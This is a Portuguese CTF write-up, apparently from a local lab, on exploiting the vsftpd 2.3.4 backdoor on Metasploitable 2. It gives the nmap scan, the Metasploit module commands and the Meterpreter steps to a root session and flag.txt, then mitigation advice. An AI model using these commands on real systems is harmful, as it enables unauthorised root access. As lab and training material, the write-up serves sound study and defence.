# 🚩 Write-up CTF — Exploração Controlada do Serviço vsftpd 2.3.4

> ⚠️ **Aviso de Ética e Escopo:** Este write-up documenta um desafio de *Capture The Flag (CTF)* realizado exclusivamente em ambiente controlado e isolado de laboratório local (máquina virtual *Host-Only*) para fins educacionais, estudo de vulnerabilidades e defesa cibernética.

---

## 1. Visão Geral do Desafio

* **Tipo de Atividade:** Capture The Flag (CTF) — Ambiente Local
* **Estação de Análise:** Kali Linux (`192.168.56.102`)
* **Alvo (Lab):** Metasploitable 2 (`192.168.56.101`)
* **Serviço Vulnerável:** FTP — `vsftpd 2.3.4` (Porta `21/tcp`)
* **Ferramentas Principais:** Nmap, Metasploit Framework (`msfconsole` / Meterpreter)
* **Objetivo:** Identificar um serviço legado com falha crítica exposta na rede, obter acesso remoto controlado utilizando o Metasploit Framework, enumerar o sistema de arquivos e capturar a *flag* (`flag.txt`).

---

## 2. Reconhecimento e Enumeração

A primeira etapa consistiu na varredura de portas e identificação de versões dos serviços ativos no host alvo (`192.168.56.101`):

```bash
nmap -sV -sC -p 21 192.168.56.101
```

### Principais Achados:
* **Porta `21/tcp` (Aberta):** Executando o daemon **`vsftpd 2.3.4`**.
* **Diagnóstico:** A versão `2.3.4` do *vsftpd* (distribuída de forma comprometida em 2011) possui uma *backdoor* embutida no código-fonte que abre uma *bind shell* na porta **`6200/tcp`** sempre que um nome de usuário contendo a sequência de caracteres `:)` (smiley) é enviado durante a tentativa de autenticação.

---

## 3. Validação da Falha com Metasploit Framework

Com o serviço e a versão mapeados, o **Metasploit (`msfconsole`)** foi utilizado para carregar o módulo correspondente à falha e estabelecer a sessão remota:

1. **Seleção do módulo e configuração dos parâmetros:**
   ```bash
   msf > use exploit/unix/ftp/vsftpd_234_backdoor
   msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
   msf exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.56.102
   msf exploit(unix/ftp/vsftpd_234_backdoor) > run
   ```
2. **Estabelecimento da Sessão (`Meterpreter`):**
   * Após a execução do módulo, foi aberta uma sessão remota (`Meterpreter session 1 opened`) com privilégios elevados (`uid=0(root)`).

---

## 4. Pós-Exploração e Captura da Flag

Com o canal de comunicação ativo no alvo (`192.168.56.101`), foi realizada a enumeração de rede e navegação pelos diretórios do sistema até a identificação da *flag*:

1. **Validação de interface de rede no alvo:**
   ```bash
   meterpreter > ifconfig
   # Interface eth0 confirmada no IP 192.168.56.101
   ```
2. **Enumeração de diretórios de usuários (`/home`):**
   ```bash
   meterpreter > cd /home
   meterpreter > ls -la
   # Identificado o diretório /home/msfadmin com data de modificação recente
   ```
3. **Localização e leitura da Flag:**
   ```bash
   meterpreter > cd /home/msfadmin
   meterpreter > ls -la
   meterpreter > cat flag.txt
   ```
   * **Resultado:** Arquivo `/home/msfadmin/flag.txt` localizado e lido com sucesso, confirmando a conclusão do desafio.

---

## 5. Lições Aprendidas (Troubleshooting)

* **Seleção de Payload e Arquitetura:** Durante a configuração no `msfconsole`, a listagem geral de payloads exibiu centenas de opções para arquiteturas embarcadas (`aarch64`, `mips`, `armbe`), incompatíveis com o alvo x86. A definição direta do payload compatível e o ajuste correto do `LHOST` (`192.168.56.102`) permitiram o estabelecimento estável da sessão Meterpreter.
* **Comandos Nativos do Meterpreter:** O ambiente Meterpreter possui comandos próprios de navegação e rede (`ifconfig`, `ls -la`, `cd`, `cat`, `search -f`), dispensando utilitários modernos do Linux como `ip a` durante a triagem inicial.

---

## 6. Análise de Impacto e Mitigação (Hardening)

* **Causa Raiz:** Execução de versão comprometida e obsoleta de servidor FTP (`vsftpd 2.3.4`) exposta na rede, permitindo execução remota de comandos com privilégios administrativos (`root`) sem necessidade de credenciais válidas.
* **Recomendações Defensivas:**
  1. **Gestão de Patches e Integridade:** Substituir imediatamente o `vsftpd 2.3.4` por uma versão oficial atualizada e verificar sempre a assinatura criptográfica/hash (`SHA256`) dos pacotes antes da implantação.
  2. **Migração para Protocolo Seguro:** Desativar o serviço FTP tradicional (porta `21/tcp`, sem criptografia) e adotar **SFTP** (sobre SSH) para transferência segura de arquivos.
  3. **Segmentação de Rede e Firewall:** Bloquear conexões externas desnecessárias e restringir o acesso administrativo e de transferência de arquivos apenas para endereços IP autorizados.
  4. **Princípio do Menor Privilégio:** Evitar que serviços de rede sejam executados diretamente sob o contexto de `root`, limitando o impacto em caso de comprometimento.

---

📑 *As evidências visuais detalhadas de cada etapa da enumeração e captura estão disponíveis no arquivo complementar [`writeup-ctf-vsftpd.pdf`](./writeup-ctf-vsftpd.pdf).*
